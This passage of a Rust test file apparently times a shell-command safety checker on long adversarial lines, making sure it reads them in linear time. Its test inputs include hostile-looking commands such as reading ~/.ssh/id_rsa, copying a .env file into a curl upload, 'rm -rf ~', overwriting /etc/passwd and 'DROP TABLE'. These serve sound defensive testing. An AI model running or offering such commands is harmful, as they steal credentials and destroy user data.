    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_pattern_in_the_options_of_rspec_is_read_once_for_the_commands_after_it() {
    let _serial = serial();
    // The options a line sets are in the environment of every command after
    // it, but a pattern in them is expanded once for the line, and a value
    // that expands to more than a few paths is only known when it runs: one
    // of 64 paths of 400 bytes (a safe one, and one with groups of a single
    // alternative besides) took 1.8 s and 4.7 s at the length limit when each
    // command expanded it again and judged each path, against 0.2 s for a
    // value of no pattern. The line grows with its commands, which the time
    // follows, so it is held to a fixed bound, with room for a machine
    // several times slower, at 16 KB and up to the length limit. A list of
    // paths at its commas, outside any group, counts as the same number of
    // paths: four of 64 took 1.4 s when it counted none.
    let (shell, paths) = (Shell::Posix, posix());
    let long = "d".repeat(400);
    let groups = |count: usize| "{a,b}".repeat(count);
    let list =
        |name: &'static str, paths: usize| (name, format!("-P {}", vec!["a"; paths].join(",")));
    for (what, values, unit) in [
        (
            "SPEC_OPTS with a brace pattern of 64 paths, then many commands",
            vec![("SPEC_OPTS", format!("-P spec/{long}{}", groups(6)))],
            "x; ",
        ),
        (
            "SPEC_OPTS with a brace pattern of 64 paths and groups of one, then many commands",
            vec![(
                "SPEC_OPTS",
                format!("-P {long}{}{}", groups(6), "{c}".repeat(20)),
            )],
            "x; ",
        ),
        (
            "SPEC_OPTS with a brace pattern of the most paths read, then many commands",
            vec![("SPEC_OPTS", format!("-P spec/{long}{{a,b,c}}{}", groups(2)))],
            "x; ",
        ),
        (
            "RUBOCOP_OPTS with a brace pattern of 64 paths, then many commands",
            vec![("RUBOCOP_OPTS", format!("-P spec/{long}{}", groups(6)))],
            "x; ",
        ),
        (
            "TESTOPTS with a brace pattern of 64 paths, then many commands",
            vec![("TESTOPTS", format!("-P spec/{long}{}", groups(6)))],
            "x; ",
        ),
        (
            "four options with a list of 64 paths at its commas, then many commands",
            vec![
                list("SPEC_OPTS", 64),
                list("TESTOPTS", 64),
                list("TEST_OPTS", 64),
                list("TESTOPT", 64),
            ],
            "x;",
        ),
    ] {
        assert_within(
            what,
            Duration::from_secs(1),
            &[16, 64],
            |line| took(line, shell, &paths),
            |size| {
                let head: String = values
                    .iter()
                    .map(|(name, value)| ["export ", name, "='", value, "'; "].concat())
                    .collect();
                format!("{head}{}", filled(unit, size, head.len()))
            },
        );
    }
}

// ---- `classify`, `explain` and the tree it draws, over the lines `robust.rs` reads ----

/// How long the slowest of `classify`, `explain` and the tree `explain`
/// draws takes on `line`, each the quickest of three runs: a bound holds for
/// each. The tree is timed apart from the reading it draws, as a caller pays
/// for it apart: it holds every argument of every unit, megabytes for a line
/// read many ways.
#[allow(
    clippy::disallowed_methods,
    reason = "the guard keeps no clock; only a test times it, to catch a quadratic read"
)]
fn took_explained(line: &str, shell: Shell, paths: &Paths) -> Duration {
    let quickest = |run: &mut dyn FnMut() -> Duration| (0..3).map(|_| run()).min();
    let explained = quickest(&mut || {
        let started = Instant::now();
        let _ = explain(line, shell, paths);
        started.elapsed()
    });
    let explanation = explain(line, shell, paths);
    let drawn = quickest(&mut || {
        let started = Instant::now();
        let _ = explanation.to_string();
        started.elapsed()
    });
    [explained, drawn]
        .into_iter()
        .flatten()
        .fold(took(line, shell, paths), Duration::max)
}

/// [`took_explained`] of one run each, for `steady_by`, which times a pair
/// again while it is over its ratio.
#[allow(
    clippy::disallowed_methods,
    reason = "the guard keeps no clock; only a test times it, to catch a quadratic read"
)]
fn took_explained_once(line: &str, shell: Shell, paths: &Paths) -> Duration {
    let started = Instant::now();
    let _ = classify(line, shell, paths);
    let classified = started.elapsed();
    let started = Instant::now();
    let explanation = explain(line, shell, paths);
    let explained = started.elapsed();
    let started = Instant::now();
    let _ = explanation.to_string();
    classified.max(explained).max(started.elapsed())
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_long_run_of_open_brackets_is_read_in_linear_time() {
    let _serial = serial();
    // A `[` with no `]` after it is a plain character; reading each one must
    // not scan to the end of the line again.
    for (shell, head, tail, paths) in open_bracket_shapes() {
        assert_linear_by(
            &format!("{head}[[[…{tail} in {shell:?}"),
            |line| took_explained(line, shell, &paths),
            |size| open_brackets(head, tail, size),
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn nested_loops_that_may_turn_on_dotglob_are_read_in_linear_time() {
    let _serial = serial();
    // Each loop body is judged with hidden names matching when the line ever
    // turns that on; that must not scan every loop's text again.
    assert_linear_by(
        "130 loops around echo a; …",
        |line| took_explained(line, Shell::Posix, &posix()),
        dotglob_loops,
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_trap_in_a_substitution_in_a_trap_is_read_in_linear_time() {
    let _serial = serial();
    // A `trap "$(…)"` has its substitution read where it stands; reading it
    // again inside the trap's script would double the work at each level.
    // The deep line's time is set by its levels, not its length, so it is
    // held to a bound; the wide one's by its word, so it is held to how
    // its time grows.
    let took_deep = took_explained(&deep_traps(), Shell::Posix, &posix());
    assert!(
        under("traps nested deep", took_deep, Duration::from_millis(200)),
        "took {took_deep:?}"
    );
    assert_linear_by(
        "trap \"$(trap \"$(… echo aaa…)\" EXIT)\" EXIT",
        |line| took_explained(line, Shell::Posix, &posix()),
        wide_traps,
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn brace_lists_and_redirects_in_loops_are_read_in_linear_time() {
    let _serial = serial();
    // A word of many brace lists would make the product of their sizes in
    // words; a redirect in a loop is read with each word in place. The
    // arguments of a command are spelt out, each as many words as its lists
    // make, up to as many words as a line of its length can hold of its own
    // and a count of bytes: many words of many lists, lists in an option,
    // ones that are only known when they run, and the programs that read
    // every operand against every other (rsync).
    let each_made = "{a,b}".repeat(8);
    for (head, part, tail) in [
        ("cat ~/.ssh/", "{a,b}", ""),
        ("cat ", "{a,b}", ""),
        ("cp ~/", "{a,b}", " /tmp"),
        ("echo ", "{a,b} ", ""),
        ("echo ", "{1..3} ", ""),
        ("echo ", "{a,$x} ", ""),
        ("bash ", "{-c,x} ", ""),
        ("git ", "{-c,a=b} ", "log"),
        ("mkdir -p ", "src/{a,b}/{c,d} ", ""),
        ("echo ", &format!("{each_made} "), ""),
        ("rm -f ", &format!("{each_made}{each_made} "), ""),
        ("echo ", "{a,b}; echo ", "x"),
        ("sh -c 'echo ", "{a,b} ", "'"),
        ("rsync -a ", "{1..256} ", "host:"),
        ("rsync -a ", "{1..9} ", "host:"),
        ("rsync -a ", "a ", "host:"),
        ("tar czf x.tgz ", "~/{1..256} ", ""),
        ("cat ", "{1..256} ", ""),
        ("cp ", "{1..256} ", "x"),
        ("find . ", "{{1..300},-delete} ", ""),
        ("cat ", "~/.ssh/id_rsa{,{1..300}} ", ""),
        ("git -C ", "{'',} ", "status"),
        ("bash 2>/dev/null ", "{-c,x} ", ""),
        ("echo ", "'{'\\ ", "x"),
        ("echo >/dev/null ", "'{'\\ ", "x"),
        ("echo ", "{'a'\\ ", "x"),
        // A list the grammar cuts after its `{`, nodes that touch, joined
        // as one word however many there are.
        ("echo ", "{$1", ""),
        ("echo ", "{\\{", ""),
        ("echo ", "{\\}", ""),
        ("echo ", "{\\a", ""),
        ("xargs echo ", "{$1", ""),
        ("find . -exec echo ", "{$1", " \\;"),
        ("echo >/dev/null ", "{\\a", ""),
        ("", "node {-e,'1'}; ", ""),
        ("", "python3 {-c,'1'}; ", ""),
        ("", "node -e '1'; ", ""),
        ("", "export {A,B}; ", ""),
        ("", "shopt -u {dotglob,}; ", ""),
        ("", "for a in 1 2 3; do cat < ~/x$a; done; ", ""),
        ("for a in 1 2 3; do ", "cat < ~/x$a; ", "; done"),
    ] {
        assert_linear_by(
            &format!("{head}{part}…"),
            |line| took_explained(line, Shell::Posix, &posix()),
            |size| {
                format!(
                    "{head}{}{tail}",
                    filled(part, size, head.len() + tail.len())
                )
            },
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn short_lines_of_lists_that_make_many_words_are_read_quickly() {
    let _serial = serial();
    // A short line cannot make more words than a line of its length holds:
    // lists of hundreds of words, many times over, are a few words past the
    // first, and a command that reads every operand against every other
    // stays quick.
    for (what, line) in [
        (
            "rsync with 360 lists of 256 words",
            format!("rsync -a {}host:", "{1..256} ".repeat(360)),
        ),
        (
            "tar with 300 lists of 256 words",
            format!("tar czf x.tgz {}", "~/{1..256} ".repeat(300)),
        ),
        (
            "find in find in find, each over 256 places",
            "find {1..256} -exec find {1..256} -exec find {1..256} -exec rm {} \\; \\; \\;"
                .to_string(),
        ),
        (
            "a secret and 300 more words, many times",
            format!("cat {}", "~/.ssh/id_rsa{,{1..300}} ".repeat(100)),
        ),
    ] {
        let took = took_explained(&line, Shell::Posix, &posix());
        assert!(
            under(what, took, Duration::from_millis(250)),
            "{what}: took {took:?}"
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn long_words_of_many_lists_are_read_quickly() {
    let _serial = serial();
    // Words of 700 bytes and sixteen lists of eight make hundreds of long
    // words each, read one element at a time past what a line spells out:
    // what is spent on them is the line's, so a line of them is read in the
    // time the same bytes of plain words take.
    let word = format!("{}{} ", "a".repeat(700), "{a,b,c,d,e,f,g,h}".repeat(16));
    for (head, tail) in [
        ("rsync -a ~/", "h:"),
        ("curl -T ", " http://h/"),
        ("install ", " /tmp/x"),
        ("tar czf x.tgz ", ""),
        ("cp $HOME/", "/tmp/x"),
        ("zip -r x.zip ", ""),
        ("sed -i s/a/b/ ", ""),
    ] {
        let line = format!(
            "{head}{}{tail}",
            word.repeat((64 * 1024 - head.len() - tail.len()) / word.len())
        );
        let what = format!("{head}… 64 KB of long words with many lists");
        let took = took_explained(&line, Shell::Posix, &posix());
        assert!(
            under(&what, took, Duration::from_millis(500)),
            "{what}: took {took:?}"
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_package_runner_read_two_ways_many_times_is_read_in_linear_time() {
    let _serial = serial();
    for group in PACKAGE_RUNNERS {
        assert_linear_by(
            group,
            |line| took_explained(line, Shell::Posix, &posix()),
            |size| format!("{}rm -rf ~", filled(group, size, "rm -rf ~".len())),
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn scripts_read_from_descriptors_many_times_are_read_in_linear_time() {
    let _serial = serial();
    // A script read from a descriptor is judged by the one redirect the
    // shell opens it with, found by a lookup: not every redirect of the
    // line for every script, and not every redirect that covers it. Half of
    // the line is the commands, half the redirects of the group around them
    // (the same on each, or each a file of its own), or a group of its own
    // for each command.
    let same = |at: usize| " 3<a".repeat(at);
    let own = |at: usize| (0..at).fold(String::new(), |all, n| all + &format!(" 3<~/{n}"));
    let redirects: [(&str, Maker<'_>, usize); 3] = [
        ("{ bash /dev/fd/3;", &same, 4),
        ("{ . /dev/fd/3;", &same, 4),
        ("{ bash /dev/fd/3;", &own, 10),
    ];
    for (unit, redirect, width) in redirects {
        assert_linear_by(
            &format!("{unit}… }}{}…", redirect(2)),
            |line| took_explained(line, Shell::Posix, &posix()),
            |size| {
                let units = filled(unit, size / 2, 1);
                let count = size / 2 / width;
                format!("{units}}}{}", redirect(count))
            },
        );
    }
    assert_linear_by(
        "{ : ; } 3<~/0; … { bash /dev/fd/3; } 3<a; …",
        |line| took_explained(line, Shell::Posix, &posix()),
        |size| {
            let groups = (0..size / 2 / 20)
                .fold(String::new(), |all, n| all + &format!("{{ :; }} 3<~/{n}; "));
            format!(
                "{groups}{}",
                filled("{ bash /dev/fd/3; } 3<a; ", size / 2, 0)
            )
        },
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn words_zsh_reads_another_way_many_times_are_read_in_linear_time() {
    let _serial = serial();
    // A line past the forks is never slow.
    for (head, tail) in EXTENDED_GLOB {
        let tail = format!("rm -rf .gi#t; {tail}");
        assert_linear_by(
            &format!("{head}ls a#b; …"),
            |line| took_explained(line, Shell::Posix, &posix()),
            |size| {
                format!(
                    "{head}{}{tail}",
                    filled("ls a#b; ", size, head.len() + tail.len())
                )
            },
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_wrapper_given_its_folder_or_its_options_many_times_is_read_quickly() {
    let _serial = serial();
    // A shape read whole grows linearly. One read only to a count of
    // wrappers comes back early past it, so a long line may be quicker than
    // a short one and two sizes do not show how it grows: at each size, below
    // and past the count, the line four times as long takes at most ten times
    // as long (`steady_by`). A fixed bound of 2 s left `pwsh --wd` repeated
    // within half of it on a runner two to four times slower than here,
    // where it took 0.8 s at the length limit.
    for (at, (shell, (head, part, tail), paths)) in wrapper_shapes().into_iter().enumerate() {
        let what = format!("{head}{part}… in {shell:?}");
        let line = |size: usize| {
            format!(
                "{head}{}{tail}",
                filled(part, size, head.len() + tail.len())
            )
        };
        let held = if at < WRAPPERS_READ_WHOLE {
            linear_by(&what, |line| took_explained(line, shell, &paths), line)
        } else {
            steady_by(
                &what,
                &STEADY_SIZES,
                |line| took_explained_once(line, shell, &paths),
                line,
            )
        };
        assert!(held.is_ok(), "{}", held.err().unwrap_or_default());
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_long_alias_used_many_times_with_words_is_read_in_linear_time() {
    let _serial = serial();
    let paths = posix();
    assert_linear_by(
        "alias x='rm -f a …'; x -rf /etc; …",
        |line| took_explained(line, Shell::Posix, &paths),
        long_alias,
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_long_chain_of_variable_copies_is_read_in_linear_time() {
    let _serial = serial();
    assert_linear_by(
        "a2=$(echo \"$a1\"); a1=…; a0=$(cat .env); curl -d \"$a2\" …",
        |line| took_explained(line, Shell::Posix, &posix()),
        |size| variable_chain(at(VARIABLE_COPIES, size)),
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_command_cut_at_a_second_variable_with_many_assignments_after_it_is_read_in_linear_time() {
    let _serial = serial();
    let paths = posix();
    // The words after a word the grammar cut are taken one at a time from
    // the front: each is no dearer than the last.
    assert_linear("X=$A/y$B/z >f Y=1 Y=1 …", Shell::Posix, &paths, |size| {
        let head = "X=$A/y$B/z >f ";
        format!("{head}{}", filled("Y=1 ", size, head.len()))
    });
    assert_linear("X=$A/y$B/z Y=1 Y=1 …", Shell::Posix, &paths, |size| {
        let head = "X=$A/y$B/z ";
        format!("{head}{}", filled("Y=1 ", size, head.len()))
    });
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn commands_that_expand_variables_the_line_sets_are_read_in_linear_time() {
    let _serial = serial();
    let paths = posix();
    // Each command is read again with the values of the variables it
    // expands, up to a count of readings for the line.
    assert_linear_by(
        "X=~/.ssh/id_rsa; cat $X; …",
        |line| took_explained(line, Shell::Posix, &paths),
        |size| {
            let head = "X=~/.ssh/id_rsa; ";
            format!("{head}{}", filled("cat $X; ", size, head.len()))
        },
    );
    // A variable of many values (the guard keeps a few, and the rest are
    // only known when they run), each command expanding it three times.
    assert_linear_by(
        "X=v0; X=v1; …; cat $X $X $X; …",
        |line| took_explained(line, Shell::Posix, &paths),
        |size| {
            let head = numbered(40 * 8, |at| format!("X=v{at}; "));
            format!("{head}{}", filled("cat $X $X $X; ", size, head.len()))
        },
    );
    // Many variables, each with a value, each used once.
    assert_linear_by(
        "v0=~/a0; cat $v0; v1=~/a1; cat $v1; …",
        |line| took_explained(line, Shell::Posix, &paths),
        |size| numbered(size, |at| format!("v{at}=~/a{at}; cat $v{at}; ")),
    );
    // Many variables, each with a value, then one long command that expands
    // each once and goes on: what reading it again costs is in its words, so
    // the guard counts them and stops past a count, which is no more than
    // the line costs.
    assert_linear_by(
        "v0=a; …; v254=a; cat $v0 … $v254 x x …",
        |line| took_explained(line, Shell::Posix, &paths),
        |size| {
            let head = (0..255)
                .map(|at| format!("v{at}=a; "))
                .collect::<Vec<_>>()
                .concat();
            let used = (0..255)
                .map(|at| format!("$v{at} "))
                .collect::<Vec<_>>()
                .concat();
            let slack = head.len() + used.len() + 4;
            format!("{head}cat {used}{}", filled("x ", size, slack))
        },
    );
    // A value of many blank-separated words, expanded many times in a
    // command: the words the copies come to are what is counted, so the
    // guard makes no copy of as many words as the value has times the line
    // expands it (the value, and the times, grow with the line).
    assert_linear_by(
        "X='a a …'; cat $X $X …",
        |line| took_explained(line, Shell::Posix, &paths),
        |size| {
            let head = format!("X='{}'; cat ", "a ".repeat(size / 8));
            format!("{head}{}", filled("$X ", size, head.len()))
        },
    );
    // A value of a few words.
    assert_linear_by(
        "X='a a … a'; cat $X $X …",
        |line| took_explained(line, Shell::Posix, &paths),
        |size| {
            let head = format!("X='{}'; cat ", "a ".repeat(16));
            format!("{head}{}", filled("$X ", size, head.len()))
        },
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_wrapper_that_names_its_output_many_times_is_read_in_linear_time() {
    let _serial = serial();
    // Each of the lines above, of 64 KB and of 16 KB: the one takes about
    // four times as long as the other, not sixteen. Nested, the line of
    // 64 KB is the one level deeper that fits, about three times as long.
    for (head, part, tail) in OUTPUT_SHAPES {
        assert_linear_by(
            &format!("{head}{part}…{tail}"),
            |line| took_explained(line, Shell::Posix, &posix()),
            |size| {
                format!(
                    "{head}{}{tail}",
                    filled(part, size, head.len() + tail.len())
                )
            },
        );
    }
    assert_linear_by(
        "script -c ls -O /etc/passwd -O a0 -O a1 …",
        |line| took_explained(line, Shell::Posix, &posix()),
        numbered_outputs,
    );
    assert_linear_by(
        "strace -o '|strace -o …' ls",
        |line| took_explained(line, Shell::Posix, &posix()),
        nested_outputs,
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn input_redirects_over_many_units_are_read_in_linear_time() {
    let _serial = serial();
    // Each redirect is read once for the whole group it covers, not once for
    // each unit in it.
    for line in input_redirects_over_many_units() {
        let took = took_explained(&line, Shell::Posix, &posix());
        assert!(
            under(&head(&line), took, Duration::from_secs(2)),
            "took {took:?}"
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn an_exec_with_many_options_and_redirects_is_read_in_linear_time() {
    let _serial = serial();
    // Whether `exec` has a command to run is told once, when it is added, not
    // by reading its options again for each redirect that opens a descriptor
    // (`3<x`, which is noted for each).
    assert_linear(
        "exec -c -c … 3<x 3<x …",
        Shell::Posix,
        &posix(),
        exec_options_then_redirects,
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_home_set_from_the_working_folder_is_read_in_linear_time() {
    let _serial = serial();
    // A home from `$PWD` is a relative value, kept as any is, and judged once
    // for each `git` against the values before it: the folders the line may
    // be in (eight `cd … || true`) do not multiply them.
    for (what, head, unit) in HOME_FROM_PWD {
        assert_linear(what, Shell::Posix, &posix(), |size| {
            homes_from_the_working_folder(size, head, unit)
        });
    }
}

/// How many of the shapes of [`wrapper_shapes`] are read whole, before the
/// ones read only to a count.
const WRAPPERS_READ_WHOLE: usize = 8;

/// `script` given its output and then a file of its own, `-O a0 -O a1 …`,
/// as many times as fit in `size` bytes.
fn numbered_outputs(size: usize) -> String {
    let mut line = "script -c ls -O /etc/passwd ".to_string();
    for at in 0.. {
        let word = format!("-O a{at} ");
        if line.len() + word.len() > size {
            break;
        }
        line += &word;
    }
    line
}

// ---- archives ----

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_long_chain_of_dash_c_is_read_in_linear_time() {
    let _serial = serial();
    // Each `-C` is joined to the one before it; the chain must stay bounded,
    // not be copied onto every later member. At 64 KB the line holds the
    // counts written here (`at`), at 16 KB a quarter of them.
    assert!(dash_c_chain(8_000, 3_000).len() <= 64 * 1024);
    assert_linear(
        "tar -cf x.tar --remove-files -Ca … * …",
        Shell::Posix,
        &posix(),
        |size| dash_c_chain(at(8_000, size), at(3_000, size)),
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn many_options_and_folders_of_an_unpacker_are_read_in_linear_time() {
    let _serial = serial();
    // Each folder is judged once, and a run of `-H` looks one word ahead. At
    // 64 KB or less each line holds the counts written here (`at`), at a
    // quarter of the size a quarter of them.
    let lines: [(&str, Shell, Maker); 7] = [
        ("tar -xf x.tar -H …", Shell::Posix, &|size| {
            format!("tar -xf x.tar{}", " -H".repeat(at(6_000, size)))
        }),
        ("cpio -i -D build …", Shell::Posix, &|size| {
            format!("cpio -i{}", " -D build".repeat(at(3_000, size)))
        }),
        ("unrar x a.rar b/ …", Shell::Posix, &|size| {
            format!("unrar x a.rar{}", " b/".repeat(at(7_000, size)))
        }),
        ("unrar x a.rar b0/ b1/ …", Shell::Posix, &|size| {
            let folders = (0..at(1_500, size)).fold(String::new(), |mut folders, n| {
                folders.push_str(" b");
                folders.push_str(&n.to_string());
                folders.push('/');
                folders
            });
            format!("unrar x a.rar{folders}")
        }),
        ("jar xf a.jar -C b …", Shell::Posix, &|size| {
            format!("jar xf a.jar{}", " -C b".repeat(at(5_000, size)))
        }),
        ("pax -r -s ,a,b, …", Shell::Posix, &|size| {
            format!("pax -r{}", " -s ,a,b,".repeat(at(3_000, size)))
        }),
        (
            "[IO.Compression.ZipFile]::ExtractToDirectory(…); …",
            Shell::PowerShell,
            &|size| {
                "[IO.Compression.ZipFile]::ExtractToDirectory('x.zip', 'b'); ".repeat(at(300, size))
            },
        ),
    ];
    for (what, shell, line) in lines {
        assert!(line(64 * 1024).len() <= 64 * 1024, "{what}");
        let paths = if shell == Shell::Posix {
            posix()
        } else {
            windows()
        };
        assert_linear(what, shell, &paths, line);
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn many_archives_written_are_read_in_linear_time() {
    let _serial = serial();
    for (what, start, part) in [
        ("tar -c -f ~/a -f ~/b …", "tar -c", " -f ~/a"),
        ("cpio -o -F ~/a …", "cpio -o", " -F ~/a -O ~/b"),
        ("pax -w -f ~/a …", "pax -w", " -f ~/a"),
        ("jar cf … @a …", "jar c", " -f ~/a @x"),
        ("aunpack -X ~ \"$O\" …", "aunpack", " -X ~ \"$O\" a.zip"),
        ("zip x.zip -O ~/a …", "zip x.zip", " -O ~/a"),
    ] {
        assert_linear(what, Shell::Posix, &posix(), |size| {
            format!("{start}{}", filled(part, size, start.len()))
        });
    }
}

// ---- compressors ----

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn many_files_and_options_are_read_in_linear_time() {
    let _serial = serial();
    for (what, start, part) in [
        ("gzip ~/a ~/b …", "gzip", " ~/a"),
        ("gzip -d ~/x.gz ~/y.gz …", "gzip -d", " ~/x.gz ~/y.tgz"),
        ("zstd -S -o …", "zstd --rm", " -S x -o ~/o -D d ~/x"),
        ("lz4 \"-$L\" …", "lz4", " \"-$L\" ~/a"),
        ("xz --files=l …", "xz", " --files=l -k -T 4"),
    ] {
        assert_linear(what, Shell::Posix, &posix(), |size| {
            format!("{start}{}", filled(part, size, start.len()))
        });
    }
}

// ---- database clients and the text they get ----

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_where_is_found_for_every_verb_in_one_pass() {
    let _serial = serial();
    let (shell, paths) = (Shell::Posix, posix());
    // Each verb that needs a `WHERE` used to look for it to the end of the
    // text, and a verb in an open parenthesis never found the end.
    assert_linear("psql -c DELETE (DELETE (…", shell, &paths, |size| {
        format!("psql -c '{}'", filled("DELETE (", size, 20))
    });
    assert_linear("mysql -e DELETE (DELETE (…", shell, &paths, |size| {
        format!("mysql -e '{}'", filled("DELETE (", size, 20))
    });
    assert_linear("UPDATE (UPDATE (…", shell, &paths, |size| {
        format!("psql -c '{}'", filled("UPDATE (", size, 20))
    });
    // A group whose escapes make the shells read it differently.
    assert_linear("a piped group of escapes", shell, &paths, |size| {
        let part = filled("\\x41\\101 DELETE (", size, 100);
        format!("{{ echo -n '{part}'; echo -n '\\x41\\101 '; echo '\\x41\\101 '; }} | mysql")
    });
    // `THEN DELETE` looked back to a `WHEN` for each one.
    assert_linear("MERGE … THEN DELETE …", shell, &paths, |size| {
        format!("psql -c 'MERGE {}'", filled("THEN DELETE ", size, 20))
    });
    // A `WHERE` after each verb of a nest.
    assert_linear("DELETE (DELETE (… WHERE …", shell, &paths, |size| {
        let opens = filled("DELETE (", size / 2, 10);
        let closes = filled(") WHERE x ", size / 2, 10);
        format!("psql -c '{opens}{closes}'")
    });
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn many_clients_after_a_group_too_large_to_read_are_read_quickly() {
    let _serial = serial();
    // Many clients after a big group are not read over and over.
    let line = clients_after_a_big_group();
    let took = took(&line, Shell::Posix, &posix());
    assert!(
        under("clients after a big group", took, Duration::from_secs(5)),
        "took {took:?}"
    );
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn the_files_and_programs_a_client_names_are_read_in_linear_time() {
    let _serial = serial();
    let (shell, paths) = (Shell::Posix, posix());
    // Each program is a line of its own, judged in full: past a few the
    // rest are `unknown`, and so are the files past a few.
    assert_linear("\\! ls 0 \\n \\! ls 1 …", shell, &paths, |size| {
        format!(
            "psql <<'EOF'\n{}EOF",
            numbered(size - 20, |i| format!("\\! ls {i}\n"))
        )
    });
    assert_linear("\\o f0 \\o f1 …", shell, &paths, |size| {
        format!(
            "psql -c '{}'",
            numbered(size - 20, |i| format!("\\o /home/me/f{i} "))
        )
    });
    assert_linear(
        "psql -c '\\! ls 0'; psql -c '\\! ls 1'; …",
        shell,
        &paths,
        |size| numbered(size, |i| format!("psql -c '\\! ls {i}'; ")),
    );
    assert_linear(
        "echo '\\! ls' | { psql; psql; … }",
        shell,
        &paths,
        |size| format!("echo '\\! ls' | {{ {}}}", filled("psql; ", size, 20)),
    );
    assert_linear(
        "sqlite3 x.db '.shell ls 0' '.shell ls 1' …",
        shell,
        &paths,
        |size| {
            format!(
                "sqlite3 x.db {}",
                numbered(size - 20, |i| format!("'.shell ls {i}' "))
            )
        },
    );
    // One program as long as the line.
    assert_linear("psql -c '\\! echo a; echo a; …'", shell, &paths, |size| {
        format!("psql -c '\\! {}'", filled("echo a; ", size, 20))
    });
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn many_clients_on_one_line_are_read_in_linear_time() {
    let _serial = serial();
    // Each `redis-cli del` that is given keys asks whether the line lists
    // keys; each client asks for the text fed to it. Neither may walk every
    // unit or every text of the line again.
    for part in ["redis-cli del $x; ", "psql <<< x; "] {
        assert_linear(part, Shell::Posix, &posix(), |size| filled(part, size, 0));
    }
    // Many clients of a stage that backs up to many files: the files are
    // read only to a count, reached between 16 and 24 KB, so the line is held
    // to a bound at each size up to and past it.
    assert_within(
        "a stage of backups to many clients",
        Duration::from_secs(1),
        &STAGE_SIZES,
        |line| took(line, Shell::Posix, &posix()),
        |size| {
            let mut said = String::new();
            for at in 0..size / 80 {
                let _ = write!(said, "echo '.backup /home/me/{at}.db'; ");
            }
            let clients = filled("sqlite3 ~/x.db; ", size / 2, 40);
            format!("{{ {said}}} | {{ {clients}}}")
        },
    );
    // The time grew with the clients times the programs feeding them.
    let args = "a ".repeat(1000);
    let printf = format!("printf '%s{}' {args}; ", "x".repeat(60));
    let clients = |count: usize| "psql; ".repeat(count);
    let lines = [
        // Fifteen printfs, each saying 63 KB: more than a stage may say.
        format!("{{ {}}} | {{ {}}}", printf.repeat(15), clients(1000)),
        format!(
            "{{ {}}} | {{ {}}}",
            "printf '%s' a b c; ".repeat(64),
            clients(1800)
        ),
        format!(
            "{{ echo '{}'; }} | {{ {}}}",
            "x".repeat(30_000),
            clients(5000)
        ),
        format!(
            "{{ echo '{}'; }} | {{ {}}}",
            "x".repeat(20_000),
            "sqlite3 ~/x.db; ".repeat(2500)
        ),
        format!(
            "{{ echo '{}'; }} | {{ {}}}",
            "x".repeat(20_000),
            "redis-cli; ".repeat(4000)
        ),
        // Risky: every client has a finding to give.
        format!(
            "{{ echo 'DROP TABLE t; {}'; }} | {{ {}}}",
            "x".repeat(20_000),
            "psql; ".repeat(5000)
        ),
    ];
    for line in &lines {
        let took = took(line, Shell::Posix, &posix());
        assert!(
            under(&head(line), took, Duration::from_millis(500)),
            "{} bytes took {took:?}",
            line.len()
        );
    }
}

#[test]
#[cfg_attr(
    any(coverage, debug_assertions),
    ignore = "timing: `just timing` runs it in an optimized build"
)]
fn a_stage_that_says_too_much_stays_quick() {
    let _serial = serial();
    // Five printfs of 63 KB each are more than a stage may say, and are not
    // printed in full for each client.
    assert!(under(
